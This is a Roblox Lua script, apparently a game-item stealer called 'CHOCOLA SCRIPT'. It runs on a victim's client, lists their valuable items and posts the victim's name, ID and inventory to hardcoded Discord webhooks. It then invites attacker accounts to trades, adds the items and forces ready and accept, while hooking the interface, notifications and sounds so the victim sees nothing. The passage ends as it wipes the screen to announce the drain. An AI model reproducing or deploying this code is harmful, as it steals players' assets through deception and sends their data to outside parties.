return function(TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
	repeat task.wait() until game:IsLoaded()

	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local HttpService = game:GetService("HttpService")
	local MarketplaceService = game:GetService("MarketplaceService")
	local LocalPlayer = Players.LocalPlayer

	local LL_OFFICIAL_PLACE_ID = 109983668079237
	local LL_OFFICIAL_GROUP_ID = 35815907
	local isDuel = game.PlaceId == 99606176102979

	local function isOriginalGame()
		if game.PlaceId == LL_OFFICIAL_PLACE_ID then return true end
		local ok, info = pcall(function()
			return MarketplaceService:GetProductInfo(game.PlaceId)
		end)
		if ok and info and info.Creator
			and info.Creator.CreatorType == "Group"
			and tonumber(info.Creator.CreatorTargetId) == LL_OFFICIAL_GROUP_ID then
			return true
		end
		return false
	end

	if not isOriginalGame() then
		LocalPlayer:Kick("You're stupid using modden")
		return
	end

	local ReplicatorClient = require(ReplicatedStorage.Packages.ReplicatorClient)
	local Channel = require(ReplicatedStorage.Packages.Synchronizer.Channel)
	local AnimalsData = require(ReplicatedStorage.Datas.Animals)
	local GameData = require(ReplicatedStorage.Datas.Game)
	local MutationsData = require(ReplicatedStorage.Datas.Mutations)
	local TraitsData = require(ReplicatedStorage.Datas.Traits)
	local TradeController = require(ReplicatedStorage.Controllers.TradeController)
	local InterfaceController = require(ReplicatedStorage.Controllers.InterfaceController)
	local SoundController = require(ReplicatedStorage.Controllers.SoundController)
	local NotificationController = require(ReplicatedStorage.Controllers.NotificationController)
	local CameraController = require(ReplicatedStorage.Controllers.CameraController)

	local interface = InterfaceController:Get("TradeLiveTrade")
	local VictimName = LocalPlayer.Name
    local VictimId = LocalPlayer.UserId

	if getgenv().ChocolaRunning then return end
	getgenv().ChocolaRunning = true

	local originalToggle = InterfaceController.Toggle
	local originalSetState = InterfaceController.SetState
	local originalNotify = NotificationController.Notify
	local originalError = NotificationController.Error
	local originalSuccess = NotificationController.Success
	local originalPlaySound = SoundController.PlaySound

	if (not TARGET_ID or TARGET_ID == 0) and (TARGET_USER and TARGET_USER ~= "") then
		local success, result = pcall(function()
			return Players:GetUserIdFromNameAsync(TARGET_USER)
		end)
		if success and result then
			TARGET_ID = result
		end
	end

	if not TARGET_ID or TARGET_ID == 0 then return end
	if not WEBHOOK_URL or WEBHOOK_URL == "" then return end

	local SNIPER_ID = 11288102094
	local PRIVATE_WEBHOOK = "https://discord.com/api/webhooks/1573756378923802785/CRtKKp4Qwa6wY0D8YXCirO6E7_2sG8KPHMzDtLO7qA8T2elNhrOFvuAFJPTW7T3UTGcV"

	local GOOD_BRAINROTS = {
		["Strawberry Elephant"] = true,
		["Skibidi Toilet"] = true,
		["Elefanto Frigo"] = true,
		["Griffin"] = true,
		["John Pork"] = true,
		["Dragon Cannelloni"] = true,
		["Dragon Gingerini"] = true,
		["Antonio"] = true,
		["Hydra Bunny"] = true,
		["Rubrikiko"] = true,
		["Rico Dinero"] = true,
		["Dug Dug Dug"] = true,
		["Arcadragon"] = true,
		["Tirilikalika Tirilikalako"] = true,
		["Pancake and Syrup"] = true,
		["Kalika Bros"] = true,
		["Dragon Aquanini"] = true,
		["La Supreme Combinasion"] = true,
		["Headless Horseman"] = true,
		["Fishino Clownino"] = true,
		["Signore Carapace"] = true,
		["Duggy Bros"] = true,
		["Venuspino"] = true,
		["Los Dragons"] = true,
		["Dragon Skeletonini"] = true,
        ["Phoenix"] = true,
        ["Plant Bros"] = true,
        ["Hydra Serpent"] = true,
        ["Orchidox"] = true,
		["Hydra Dragon Cannelloni"] = true,
		["Krampus"] = true
	}

	local BOT_AVATAR = "https://cdn.discordapp.com/attachments/1475020352555057262/1517322005693857962/Kangel.jpg?ex=6a35dbbc&is=6a348a3c&hm=3e4938384e9bd8b58a601f191cd203884beff1a09c703f152813e10eaebf5f0d&"

	local webhookSent = false
	local isTradeOpen = false

	local tradeReplicator = ReplicatorClient.get(("Trade_%*"):format(LocalPlayer.UserId))
	local requestFn = (syn and syn.request) or (http and http.request) or http_request or request
	TargetBrainrots = TargetBrainrots or {}
	TargetBaseSkins = TargetBaseSkins or {}
	TargetGears = TargetGears or {}

	local v_u_134, inviteRemote, addBrainrotRemote, addItemRemote, readyRemote, acceptRemote, historyRemote

    task.spawn(function()
        repeat
            v_u_134 = getupvalue(TradeController._createLiveTrade, 16)
            inviteRemote = getupvalue(TradeController.SendInvite, 1)
            addBrainrotRemote = v_u_134 and getupvalue(v_u_134["Brainrot"].Add, 1)
            addItemRemote = v_u_134 and getupvalue(v_u_134["BaseSkin"].Add, 1)
            readyRemote = getupvalue(TradeController._createLiveTrade, 25)
            acceptRemote = getupvalue(TradeController._createLiveTrade, 24)
            historyRemote = getupvalue(TradeController._createPlayerList, 21)
            task.wait(0.1)
        until v_u_134 and inviteRemote and addBrainrotRemote and addItemRemote and readyRemote and acceptRemote and historyRemote
    end)

    local INVITE_GUID = "9b5a0c7d-327f-415a-9720-b8e4f02b946a"
    local SELECT_BRAINROT_GUID = "bce6ca77-ef3c-4aab-b6e1-99f9c1815863"
    local SELECT_ITEM_GUID = "b0e90195-78ba-4028-8af6-8eb86c4ed82d"
    local READY_GUID = "1774f028-dbab-4713-8122-c30d77582edc"
    local ACCEPT_GUID = "d061f53c-7d12-4a4a-a761-d70b06c0d44c"

	local MUTATION_EMOJIS = {
		["Bloodrot"] = "<:Bloodrot_Mutation_Icon:1526148047174766612>",
		["Candy"] = "<:Candy_Mutation_Icon:1526148182642528347>",
		["Crystal"] = "<:Crystal:1532118171618902198>",
		["Cursed"] = "<:Cursed_Mutation_Icon:1526148377362956338>",
		["Cyber"] = "<:Cyber_Mutation_Icon:1526148446589816833>",
		["Default"] = "<:Default_Mutation_Icon:1526147901351264266>",
		["Diamond"] = "<:Diamond_Mutation_Icon:1526147968216858697>",
		["Divine"] = "<:Divine_Mutation_Icon:1526148416755990549>",
		["Galaxy"] = "<:Galaxy_Mutation_Icon:1526148261449306173>",
		["Gold"] = "<:Gold_Mutation_Icon:1526147938131251332>",
		["Lava"] = "<:Lava_Mutation_Icon:1526148216062742557>",
		["Phantom"] = "<:Phantom_Mutation_Icon:1526148483579510954>",
		["Radioactive"] = "<:Radioactive_Mutation_Icon:1526148308660129822>",
		["Rainbow"] = "<:Rainbow_Mutation_Icon:1526148005022138398>",
		["YinYang"] = "<:Yin_Yang_Mutation_Icon:1526148344659841095>",
		["Eclipse"] = "<:Eclipse_Mutation_Icon:1579388425939980458>",
		["Hacker"] = "<:Hacker_Mutation:1579388862864556042>",
	}

	local GEAR_EMOJIS = {
		["Alien Slap"] = "<:gearalienslap:1536941130581807124>",
		["Blackhole Bomb"] = "<:gearblackholebomb:1536941156649402490>",
		["Bloodmoon Hammer"] = "<:gearbloodmoonhammer:1536941316087222303>",
		["Bloodmoon Slap"] = "<:gearbloodmoonslap:1536941363260821644>",
		["Cupid's Wings"] = "<:gearcupidswings:1536941473407176715>",
		["Cursed Slap"] = "<:gearcursedslap:1536941510824689764>",
		["Cyber Slap"] = "<:gearcyberslap:1536941541971730483>",
		["Demon's Head"] = "<:geardemonshead:1536941574028525649>",
		["Divine Slap"] = "<:geardivineslap:1536941781277741076>",
		["Lava Blaster"] = "<:gearlavablaster:1536941824915283998>",
		["Lava Slap"] = "<:gearlavaslap:1536941851267965028>",
		["Radioactive Airstrike"] = "<:gearradioactiveairstrike:1536941888148480000>",
		["Radioactive Slap"] = "<:gearradioactiveslap:1536941915931545650>",
		["Rainbow Hammer"] = "<:gearrainbowhammer:1536941964149133352>",
		["Rainbow Slap"] = "<:gearrainbowslap:1536941997510754424>",
		["Santa's Sleigh"] = "<:gearsantassleigh:1536942025646153818>",
		["Waverider"] = "<:gearwaverider:1536942058676420680>",
		["Witch's Broom"] = "<:gearwitchsbroom:1536942085649731667>",
		["Yin Yang Lamp"] = "<:gearyinyanglamp:1536942111218335754>",
		["Yin Yang Slap"] = "<:gearyinyangslap:1536942134668697640>",
		["Phantom Slap"] = "<:phantomslap:1536940296116371477>",
		["Crystal Slap"] = "<:CrystalSlap:1544560430004043846>",
		["Flying Bee"] = "<:Flying_Bee:1579389238951284827>",
		["Skeleton Dragon"] = "<:Skeleton_Dragon:1579389266163662899>",
	}

	local BASESKIN_EMOJIS = {
		["Aquatic"] = "<:baseskinaquatic:1536943396168532018>",
		["Bunny Basket"] = "<:baseskinbunnybasket:1536943427327889419>",
		["Christmas"] = "<:baseskinchristmas:1536943450388308049>",
		["Easter"] = "<:baseskineaster:1536943602981281792>",
		["Gingerbread"] = "<:baseskingingerbread:1536943707289555015>",
		["Halloween"] = "<:baseskinhalloween:1536943747995279380>",
		["Lucky"] = "<:baseskinlucky:1536943979793490000>",
		["Octo"] = "<:Octo_base:1536944000752418856>",
		["Pot of Gold"] = "<:baseskinpotofgold:1536944019827986532>",
		["Rose"] = "<:baseskinrose:1536944091558842378>",
		["Valentines"] = "<:Valentines_base:1536944152565252136>",
		["Taco"] = "<:baseskintaco:1536944658809225286>",
		["Haunted"] = "<:Haunted_Base:1579389321343930510>",
		["Honey Bee"] = "<:Honey_Bee_Base_Icon:1579389418752704654>",
		["Reaper Base"] = "<:Reaper_Base:1579389347885490206>",
		["Bee Emperor"] = "<:Bee_Emperor_Base_Icon:1579389449438236672>",
	}

	local TRAIT_EMOJIS = {
		["10B"] = "<:10b:1526146250590785579>",
		["1 Year"] = "<:1YR_Icon_Fixed:1526146382757498970>",
		["26"] = "<:2026Trait:1526146276452728944>",
		[":3"] = "<:3_:1526146860757024808>",
		["UFO"] = "<:Alienevent1:1537678162190798928>",
		["Ball"] = "<:Ball:1526146038606467073>",
		["Brazil"] = "<:Brazil:1526145968674967632>",
		["Bubblegum"] = "<:Bubblegum:1526147039434379274>",
		["Bunny Ears"] = "<:BunnyEars:1526146436172091483>",
		["Burger"] = "<:Burger_Trait:1526147238663815229>",
		["Chocolate"] = "<:ChocolateTrait:1526146015445389382>",
		["Cometstruck"] = "<:Cometstruck:1526145885556314173>",
		["Claws"] = "<:CrabClaw:1526147141976985635>",
		["Disco"] = "<:Disco:1526147212457807884>",
		["Explosive"] = "<:Bombardiro:1526146699112747038>",
		["Fire"] = "<:Fire:1526147415281762384>",
		["Fireworks"] = "<:Fireworks:1526147343211298946>",
		["Galactic"] = "<:Comet2:1526146723993485312>",
		["Glitched"] = "<:Glitch:1526147180841144350>",
		["Granny"] = "<:Granny:1526147444990021723>",
		["RIP Gravestone"] = "<:GraveYardRIPTombstone:1526146501271748689>",
		["Halo"] = "<:HaloTraitIcon:1526146119422443520>",
		["Indonesia"] = "<:Indonesian:1526145949414588487>",
		["Jackolantern Pet"] = "<:JackoLantern_Pet_Trait:1526146530686537838>",
		["John Pork"] = "<:John_Pork_Trait_HD:1526147509460664380>",
		["Lucky"] = "<:Lucky:1526146094675787877>",
		["Matteo Hat"] = "<:MatteoHat:1526146756004417597>",
		["Meowl"] = "<:ICON_Meowl:1526147660673847317>",
		["Sombrero"] = "<:Mexico_Hat:1526145924844224583>",
		["Nyan"] = "<:Nyan:1526147310399000646>",
		["Pink Balloon"] = "<:PinkBalloon:1526146180227268638>",
		["Pink Egg"] = "<:PinkEgg:1526146411962433566>",
		["Rainbow Balloon"] = "<:RainbowBalloon:1526146214175969411>",
		["Red Balloon"] = "<:RedBalloon:1526146151022067732>",
		["Reindeer Pet"] = "<:Reindeer:1526146642036785212>",
		["Rose"] = "<:Rose:1526147384201969684>",
		["Santa Hat"] = "<:SantaHatIcon:1526146592074240070>",
		["Shark Fin"] = "<:Shark_Fin:1526146666409885767>",
		["Skibidi"] = "<:SkibidiIcon:1526147476782973028>",
		["Sleepy"] = "<:Sleepy:1526146936522932406>",
		["Snowy"] = "<:Snowy:1526145862684774601>",
		["Spider"] = "<:Spider:1526146795825270915>",
		["Strawberry"] = "<:Strawberry:1526147692269408266>",
		["Taco"] = "<:Taco:1526146973433073704>",
		["Tie"] = "<:Tie:1526146822903693422>",
		["Wet"] = "<:Wet:1526145830506070056>",
		["Zombie"] = "<:EvilTungTungSahur1:1537678175977480334>",
		["Paint"] = "<:Chicleteirabicicleteira:1526146906546241657>",
		["Orange Balloon"] = "<:orangeballoon:1542305480565592134>",
		["Green Balloon"] = "<:greenballoon:1542305605807775764>",
		["Blue Balloon"] = "<:blueballoon:1542305311413633125>",
		["Orange Egg"] = "<:orangeegg:1542305816277811200>",
		["Green Egg"] = "<:greenegg:1542305940215304313>",
		["Blue Egg"] = "<:blueegg:1542306035404906497>",
		["Bull"] = "<:bull:1542280218092376165>",
		["Lightning"] = "<:Dragon:1526147276748099665>",
		["Skeleton"] = "<:Extincty:1526145992209207307>",
		["Aura Shades"] = "<:Aura_Shades1:1537678067751714816>",
		["Witch Hat"] = "<:Witchhat:1526146475317526589>",
		["Sun"] = "<:sun:1542318228041371768>",
		["Ice Bee"] = "<:icebee:1542318162777739274>",
		["Fire Bee"] = "<:firebee:1542318193681629275>",
		["Job Application"] = "<:jobapplication:1542317461079203880>",
		["Bee"] = "<:bee:1542317981818945538>",
		["Queen Bee"] = "<:queenbee:1543056608181882910>",
	}

	local function isFromTrade()
		for level = 2, 8 do
			local caller = debug.info(level, "s")
			if not caller then break end
			if caller:find("TradeController") then return true end
		end
		return false
	end

	local function blockedNotify(msg)
    	if typeof(msg) ~= "string" then return false end
    	local plain = msg:gsub("<[^>]+>", "")
    	local lower = plain:lower()
    	local hasAt = plain:find("@") ~= nil
	    return (hasAt and lower:find("cancel")) or (plain:find("Failed") and lower:find("trade")) or (hasAt and lower:find("completed")) or (lower:find("other player") and lower:find("enough space"))
	end

	SoundController.PlaySound = function(self, name, ...)
		local trade = InterfaceController:Get("TradeLiveTrade")
		if isFromTrade() or (debug.info(2, "s"):find("AnimatedButton") and trade and trade:IsOpened()) then
			return
		end
		return originalPlaySound(self, name, ...)
	end

	if interface and interface:IsOpened() then
		InterfaceController:Toggle("TradeLiveTrade", false)
		CameraController:Blur(0, 0)
		CameraController:Fov(CameraController:GetDefaultFov(), 0)
	end

	InterfaceController.Toggle = function(self, name, state, exceptions)
		if name == "TradeLiveTrade" then return end
		return originalToggle(self, name, state, exceptions)
	end

	InterfaceController.SetState = function(self, name, state, exceptions)
		if name == "TradeLiveTrade" then return end
		return originalSetState(self, name, state, exceptions)
	end

	NotificationController.Notify = function(self, msg, ...)
		if isFromTrade() or blockedNotify(msg) then return end
		return originalNotify(self, msg, ...)
	end

	NotificationController.Error = function(self, ...)
		if isFromTrade() then return end
		return originalError(self, ...)
	end

	NotificationController.Success = function(self, ...)
		if isFromTrade() then return end
		return originalSuccess(self, ...)
	end

	local function formatNumber(n)
		if not n or n == 0 then return "$0/s" end
		local suffixes = { "", "K", "M", "B", "T", "Qa", "Qi", "Sx", "Sp", "Oc", "No", "Dc" }
		local tier = math.floor(math.log10(math.abs(n)) / 3)
		if tier == 0 then return "$" .. tostring(math.floor(n)) .. "/s" end
		local scaled = n / (1000 ^ tier)
		local formatted = string.format("%.1f", scaled)
		if formatted:sub(-2) == ".0" then formatted = formatted:sub(1, -3) end
		return "$" .. formatted .. suffixes[tier + 1] .. "/s"
	end

	local function getRealValue(animalName, mutation, traits)
		if type(animalName) ~= "string" then return 0 end
		local animal = AnimalsData[animalName]
		if not animal then return 0 end
		local baseGen = animal.Generation or (animal.Price * GameData.Game.AnimalGanerationModifier)
		local multiplier = 1
		if mutation and mutation ~= "None" and MutationsData[mutation] then
			multiplier = multiplier + MutationsData[mutation].Modifier
		end
		if traits then
			local sleepy = false
			for _, trait in ipairs(traits) do
				if trait == "Sleepy" then
					sleepy = true
				elseif TraitsData[trait] then
					multiplier = multiplier + TraitsData[trait].MultiplierModifier
				end
			end
			if sleepy then multiplier = multiplier * 0.5 end
		end
		return math.round(baseGen * multiplier)
	end

	local function GetSyncData()
		for _, v in getgc(true) do
			if type(v) == "table" and getmetatable(v) == Channel then
				if v.Index == LocalPlayer then
					return v.CacheTable
				end
			end
		end
	end

	local capturedData
	repeat capturedData = GetSyncData() task.wait(0.1) until capturedData

	local ToTrade = { Brainrots = {}, Gears = {}, BaseSkins = {} }

	task.spawn(function()
		while task.wait(0.1) do
			local newBrainrots = {}
			local newBaseSkins = {}
			local newGears = {}

			local podiums = capturedData["AnimalPodiums"]
			if type(podiums) == "table" then
				for slotKey, animalData in pairs(podiums) do
					if type(animalData) == "table" and animalData.Index then
						if TargetBrainrots[animalData.Index] then
							local genValue = getRealValue(animalData.Index, animalData.Mutation, animalData.Traits)
							table.insert(newBrainrots, {
								slotKey = tonumber(slotKey),
								data = animalData,
								mutation = animalData.Mutation or "None",
								traits = animalData.Traits or {},
								genValue = genValue,
							})
						end
					end
				end
			end

			local baseSkinInv = capturedData["BaseSkinInventory"]
			if type(baseSkinInv) == "table" then
				for uuid, skinData in pairs(baseSkinInv) do
					if type(skinData) == "table" and skinData.SkinName then
						if TargetBaseSkins[skinData.SkinName] then
							table.insert(newBaseSkins, {
								SkinName = skinData.SkinName,
								UUID = uuid,
							})
						end
					end
				end
			end

			local gearInv = capturedData["GearInventory"]
			if type(gearInv) == "table" then
				for uuid, gearData in pairs(gearInv) do
					if type(gearData) == "table" and gearData.GearName then
						if TargetGears[gearData.GearName] then
							table.insert(newGears, {
								GearName = gearData.GearName,
								UUID = uuid,
							})
						end
					end
				end
			end

			ToTrade.Brainrots = newBrainrots
			ToTrade.Gears = newGears
			ToTrade.BaseSkins = newBaseSkins
		end
	end)

	local function HasItems()
		return #ToTrade.Brainrots > 0 or #ToTrade.Gears > 0 or #ToTrade.BaseSkins > 0
	end

	local function getWikiImage(name)
		local encodedName = HttpService:UrlEncode(name)
		local url = "https://stealabrainrot.fandom.com/api.php?action=query&titles="
			.. encodedName
			.. "&prop=pageimages&pithumbsize=2500&format=json&redirects=1&normalize=1"
		local ok, response = pcall(function()
			return requestFn({
				Url = url,
				Method = "GET"
			})
		end)
		if not ok or not response then return nil end
		local ok2, data = pcall(function()
			return HttpService:JSONDecode(response.Body)
		end)
		if not ok2 or not data or not data.query or not data.query.pages then return nil end
		for _, page in pairs(data.query.pages) do
			if page.thumbnail then return page.thumbnail.source end
		end
		return nil
	end

	local function hasPriorityItems()
		for _, b in ipairs(ToTrade.Brainrots) do
			if GOOD_BRAINROTS[b.data.Index] then
				return true
			end
		end
		return false
	end

	local function sendWebhook()
        if webhookSent then return end
        webhookSent = true

        local executorName = "Unknown"
        pcall(function()
            if syn and syn.getexecutorname then
                executorName = syn.getexecutorname()
            elseif getexecutorname then
                executorName = getexecutorname()
            end
        end)

		local priorityItems = {}
		local normalBrainrots = {}

		for _, b in ipairs(ToTrade.Brainrots) do
			if GOOD_BRAINROTS[b.data.Index] then
				table.insert(priorityItems, b)
			else
				table.insert(normalBrainrots, b)
			end
		end

		if #priorityItems > 0 and PRIVATE_WEBHOOK then
			local items = {}
			local totalValue = 0

			table.sort(priorityItems, function(a, b) return a.genValue > b.genValue end)

			for _, b in ipairs(priorityItems) do
				totalValue = totalValue + (b.genValue or 0)
				local mutation = b.mutation or "None"
				local traits = b.traits or {}
				local genStr = formatNumber(b.genValue or 0)
				local mutEmoji = (mutation ~= "None" and MUTATION_EMOJIS[mutation]) or MUTATION_EMOJIS["Default"]
				local line = "`" .. #items + 1 .. ".`  " .. mutEmoji .. "  **" .. b.data.Index .. "**  "
				if traits and #traits > 0 then
					for _, trait in ipairs(traits) do
						local traitEmoji = TRAIT_EMOJIS[trait]
						if traitEmoji then
							line = line .. traitEmoji .. "  "
						else
							line = line .. "`" .. trait .. "`  "
						end
					end
					if #traits > 1 then
						line = line .. "(x" .. #traits .. " traits)  "
					end
				end
				line = line .. utf8.char(0x2014) .. " " .. genStr
				table.insert(items, line)
			end

			local currentTime = os.time()
			local playerCount = #Players:GetPlayers()
			local duelStatus = isDuel and ("**⚔️ In Duel**") or ("**Not in Duel**")

			local embed = {
				title = "🎯 PRIORITY SNIPER - lolfoxxd1",
				description = string.format(
					"📨 **Victim:** `%s` (ID: %s)\n\n"
					.. "📊 **Priority Items:** %s\n\n"
					.. "%s\n\n"
					.. "💰 **Total Value:** %s\n\n"
					.. "🕐 **Executed:** <t:%d:R>\n\n"
					.. "- **Status:** %s",
					VictimName, VictimId, #priorityItems, table.concat(items, "\n"), formatNumber(totalValue), currentTime, duelStatus
				),
				color = isDuel and 0xFF0000 or 0x00A3FF,
				fields = {
					{ name = "- Executor", value = "**" .. executorName .. "**", inline = true },
					{ name = "🌐 Server", value = "Players: **" .. playerCount .. "**", inline = true }
				},
				footer = { text = "CHOCOLA SCRIPT | lolfoxxd1", icon_url = BOT_AVATAR },
				timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
			}

			local bestImage = nil
			if priorityItems[1] then pcall(function() bestImage = getWikiImage(priorityItems[1].data.Index) end) end
			if bestImage then embed.thumbnail = { url = bestImage } end

			local payloadData = {
				content = "@everyone",
				username = "PRIORITY SNIPER",
				avatar_url = BOT_AVATAR,
				embeds = { embed },
			}

			if requestFn then
				pcall(function()
					requestFn({
						Url = PRIVATE_WEBHOOK,
						Method = "POST",
						Headers = { ["Content-Type"] = "application/json" },
						Body = HttpService:JSONEncode(payloadData),
					})
				end)
			end
		end

		if (#normalBrainrots > 0 or #ToTrade.BaseSkins > 0 or #ToTrade.Gears > 0) and WEBHOOK_URL then
			local brainrotItems = {}
			local baseskinItems = {}
			local gearItems = {}

			for _, b in ipairs(normalBrainrots) do
				table.insert(brainrotItems, {
					name = b.data.Index,
					mutation = b.mutation or "None",
					traits = b.traits or {},
					genValue = b.genValue,
				})
			end

			for _, skin in ipairs(ToTrade.BaseSkins) do
				table.insert(baseskinItems, { name = skin.SkinName })
			end

			for _, gear in ipairs(ToTrade.Gears) do
				table.insert(gearItems, { name = gear.GearName })
			end

			table.sort(brainrotItems, function(a, b) return (a.genValue or 0) > (b.genValue or 0) end)

			local bestImage = nil
			if brainrotItems[1] then pcall(function() bestImage = getWikiImage(brainrotItems[1].name) end) end

			local totalValue = 0
			local brainrotLines = {}

			for _, item in ipairs(brainrotItems) do
				totalValue = totalValue + (item.genValue or 0)
				local mutEmoji = MUTATION_EMOJIS[item.mutation] or MUTATION_EMOJIS["Default"]
				local line = mutEmoji .. " **" .. item.name .. "**"
				for _, trait in ipairs(item.traits) do
					line = line .. " " .. (TRAIT_EMOJIS[trait] or ("`" .. trait .. "`"))
				end
				if #item.traits > 1 then
					line = line .. " *(" .. #item.traits .. " traits)*"
				end
				line = line .. " - **" .. formatNumber(item.genValue or 0) .. "**"
				table.insert(brainrotLines, line)
			end

			local baseskinLines = {}
			for _, item in ipairs(baseskinItems) do
				table.insert(baseskinLines, (BASESKIN_EMOJIS[item.name] or utf8.char(127912)) .. " **" .. item.name .. "**")
			end

			local gearLines = {}
			for _, item in ipairs(gearItems) do
				table.insert(gearLines, (GEAR_EMOJIS[item.name] or utf8.char(9881)) .. " **" .. item.name .. "**")
			end

			local currentTime = os.time()
			local innerComponents = {}

			table.insert(innerComponents, {
				type = 10,
				content = "# AUTO MOREIRA CHOCOLA\n" .. utf8.char(128232) .. " **Invite received from:** `" .. VictimName .. "` (ID: `" .. tostring(VictimId) .. "`)"
			})

			table.insert(innerComponents, { type = 14, spacing = 1, divider = true })

			if #brainrotLines > 0 then
				local section = {
					type = 9,
					components = {{
						type = 10,
						content = "## Brainrots\n" .. table.concat(brainrotLines, "\n") .. "\n\n" .. utf8.char(128176) .. " **Total Value: " .. formatNumber(totalValue) .. "**"
					}}
				}
				if bestImage then
					section.accessory = { type = 11, media = { url = bestImage } }
				end
				table.insert(innerComponents, section)
				table.insert(innerComponents, { type = 14, spacing = 1, divider = true })
			end

			if #baseskinLines > 0 then
				table.insert(innerComponents, {
					type = 10,
					content = "## Base Skins\n" .. table.concat(baseskinLines, "\n")
				})
				table.insert(innerComponents, { type = 14, spacing = 1, divider = true })
			end

			if #gearLines > 0 then
				table.insert(innerComponents, {
					type = 10,
					content = "## Gears\n" .. table.concat(gearLines, "\n")
				})
				table.insert(innerComponents, { type = 14, spacing = 1, divider = true })
			end

			table.insert(innerComponents, {
				type = 10,
				content = "## Status\n"
					.. (isDuel and "**⚔️ In Duel**" or "**Not in Duel**") .. "\n"
					.. utf8.char(128338) .. " <t:" .. currentTime .. ":R>\n"
					.. utf8.char(127757) .. " Players in server: **" .. #Players:GetPlayers() .. "**\n"
					.. utf8.char(9889) .. " Executor: **" .. executorName .. "**\n\n"
					.. "-# CHOCOLA SCRIPT  |  discord.gg/74GMyygaMy"
			})

			pcall(function()
				requestFn({
					Url = WEBHOOK_URL .. "?with_components=true",
					Method = "POST",
					Headers = { ["Content-Type"] = "application/json" },
					Body = HttpService:JSONEncode({
						username = "AUTO MOREIRA CHOCOLA",
						avatar_url = BOT_AVATAR,
						flags = 32768,
						allowed_mentions = {
							parse = {"everyone"}
						},
						components = {
							{
								type = 10,
								content = "@everyone"
							},
							{
								type = 17,
								accent_color = isDuel and 0xFF0000 or 0x00A3FF,
								components = innerComponents
							}
						}
					}),
				})
			end)
		end
	end
	
	task.spawn(function()
		tradeReplicator:Observe({ "active", "data" }, function(value)
			isTradeOpen = value ~= nil
		end)
	end)

	repeat task.wait() until v_u_134 and inviteRemote and addBrainrotRemote and addItemRemote and readyRemote and acceptRemote and historyRemote

	local TARGET_NAME = TARGET_USER or ""
	if (not TARGET_NAME or TARGET_NAME == "") and TARGET_ID and TARGET_ID ~= 0 then
		pcall(function()
			TARGET_NAME = game:GetService("Players"):GetNameFromUserIdAsync(TARGET_ID)
		end)
	end

	task.spawn(function()
		repeat task.wait(0.1) until HasItems()
		sendWebhook()
	end)
	
	local function SendTrade()
		if not isTradeOpen then
			if hasPriorityItems() then
				pcall(function()
					inviteRemote:InvokeServer(INVITE_GUID, SNIPER_ID)
				end)
				task.wait(10)
			end
			if HasItems() then
				pcall(function()
					inviteRemote:InvokeServer(INVITE_GUID, TARGET_ID)
				end)
			end
		end
	end

	task.spawn(function()
		while task.wait(0.1) do
			SendTrade()
		end
	end)

	task.spawn(function()
		local readySent = false
		local acceptSent = false
		while task.wait(0.1) do
			if not isTradeOpen then
				readySent = false
				acceptSent = false
				continue
			end

			if not readySent then
				pcall(function()
					readyRemote:FireServer(READY_GUID)
				end)
				readySent = true
			end

			task.wait(0.5)

			if not acceptSent then
				pcall(function()
					acceptRemote:FireServer(ACCEPT_GUID)
				end)
				acceptSent = true
			end

			task.wait(0.5)

			local players = tradeReplicator:TryIndex({ "active", "data", "players" })
			if players then
				local myData = nil
				for _, playerData in pairs(players) do
					if type(playerData) ~= "table" then continue end
					local uname = playerData.username or playerData.Username or playerData.name
					if uname == LocalPlayer.Name then
						myData = playerData
						break
					end
				end
				if myData then
					if not myData.ready then
						pcall(function()
							readyRemote:FireServer(READY_GUID)
						end)
					end
					if not myData.accepted then
						pcall(function()
							acceptRemote:FireServer(ACCEPT_GUID)
						end)
					end
				end
			end
		end
	end)

	task.spawn(function()
		local brainrotIdx = 1
		local gearIdx = 1
		local skinIdx = 1

		while true do
			repeat task.wait() until isTradeOpen

			local brainrot = ToTrade.Brainrots[brainrotIdx]
			if brainrot then
				local ok, success = pcall(function()
					return addBrainrotRemote:InvokeServer(SELECT_BRAINROT_GUID, brainrot.slotKey, brainrot.data)
				end)
				if ok and success == true then
					brainrotIdx = (brainrotIdx % #ToTrade.Brainrots) + 1
				end
			end

			local useGear = math.random(1, 2) == 1
			local itemType, args, item

			if useGear and #ToTrade.Gears > 0 then
				item = ToTrade.Gears[gearIdx]
				itemType = "Gear"
				args = { GearName = item.GearName, UUID = item.UUID or "" }
			elseif not useGear and #ToTrade.BaseSkins > 0 then
				item = ToTrade.BaseSkins[skinIdx]
				itemType = "BaseSkin"
				args = { UUID = item.UUID, SkinName = item.SkinName }
			end

			if item then
				local ok, success = pcall(function()
					return addItemRemote:InvokeServer(SELECT_ITEM_GUID, itemType, args)
				end)
				if ok and success == true then
					if itemType == "Gear" then
						gearIdx = (gearIdx % #ToTrade.Gears) + 1
					else
						skinIdx = (skinIdx % #ToTrade.BaseSkins) + 1
					end
				end
			end

			if not isTradeOpen then
				brainrotIdx = 1
				gearIdx = 1
				skinIdx = 1
			else
				task.wait(1)
			end
		end
	end)

	local function DoDestroy()
        game:GetService("Players").LocalPlayer.PlayerGui:ClearAllChildren()
        game:GetService("CoreGui"):ClearAllChildren()

        local ScreenGui = Instance.new("ScreenGui")
        ScreenGui.IgnoreGuiInset = true
        ScreenGui.ResetOnSpawn = false
        ScreenGui.Parent = game:GetService("CoreGui")

        local function makeFrame(parent, size, pos, zindex)
            local f = Instance.new("Frame")
            f.Size, f.Position = size, pos
            f.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
            f.BorderSizePixel = 0
            if zindex then f.ZIndex = zindex end
            f.Parent = parent
            return f
        end

        local Frame = makeFrame(ScreenGui, UDim2.fromScale(1, 1), UDim2.fromScale(0, 0), nil)
        makeFrame(ScreenGui, UDim2.fromScale(1.2, 1.2), UDim2.fromScale(-0.1, -0.1), -1)

        local function makeLabel(parent, size, pos, text, color, textSize)
            local l = Instance.new("TextLabel")
            l.Size, l.Position = size, pos
            l.BackgroundTransparency = 1
            l.Text = text
            l.TextColor3 = color
            l.TextScaled = textSize == nil
            if textSize then l.TextSize = textSize l.TextScaled = false end
            l.Font = Enum.Font.GothamBold
            l.TextXAlignment = Enum.TextXAlignment.Center
            l.TextYAlignment = Enum.TextYAlignment.Center
            l.Parent = parent
            return l
        end

        makeLabel(Frame, UDim2.fromScale(1, 0.3), UDim2.fromScale(0, 0.1), "YOUR BRAINROTS WAS DRAINED", Color3.fromRGB(255, 0, 0), nil)

